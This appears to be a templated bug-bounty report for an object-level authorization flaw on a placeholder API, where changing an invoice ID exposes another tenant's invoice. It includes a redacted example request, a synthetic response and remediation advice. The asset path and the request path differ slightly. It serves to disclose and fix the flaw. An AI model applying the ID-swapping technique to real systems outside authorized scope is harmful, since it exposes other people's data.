# BOLA on api.example.com

**Finding ID:** FIND-001  
**Program:** example  
**Asset:** `https://api.example.com/v1/invoices/8842`  
**Demonstrated severity:** medium  
**Root cause:** `authz.object.invoice.read.missing_tenant_check`

## Summary

An attacker with normal_user_account can read another tenant's invoice by changing the invoice identifier. Demonstrated scope: one controlled victim invoice.

## Attacker prerequisites

- normal_user_account

## Reproduction steps

1. Authenticate as the attacker account.
2. Request the attacker's own invoice and record the 200 response.
3. Request the controlled victim invoice 8842 with the attacker session.
4. Observe the victim marker in the 200 response.

### Request: `request-001.raw`
```http
GET /api/invoices/8842 HTTP/1.1
Host: api.example.com
Authorization: [REDACTED_AUTH]
Accept: application/json

```

### Response: `response-001.raw`
```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: [REDACTED_COOKIE]

{"invoice_id":8842,"owner":"victim-1","marker":"victim-invoice-8842","amount":"10.00"}

```

## Expected vs actual

- Expected: The invoice should return 403 for a different tenant.
- Actual: The invoice returned 200 with the victim marker.

## Demonstrated impact

- Category: PII_ACCESS
- Affected scope: one controlled victim invoice
- Directly demonstrated: medium
- Extrapolation: Sequential identifiers observed; no mass enumeration performed.
- Not claimed: mass data exposure, all tenants affected

## Scope

- In scope: True
- Decision: `scope-5b3fa9a6bdd2a7c1`
- Policy version: 2026-11-06T00:00:00Z

## Remediation

Enforce object ownership and tenant authorization server-side for every invoice read.

## Evidence

- `evidence/request-001.raw`
- `evidence/response-001.raw`
- `oracle-result.json`
- `replay-result.json`

## Disclosure and data handling

Testing used controlled accounts and synthetic markers only. Sensitive values were redacted; no real-user data is included.
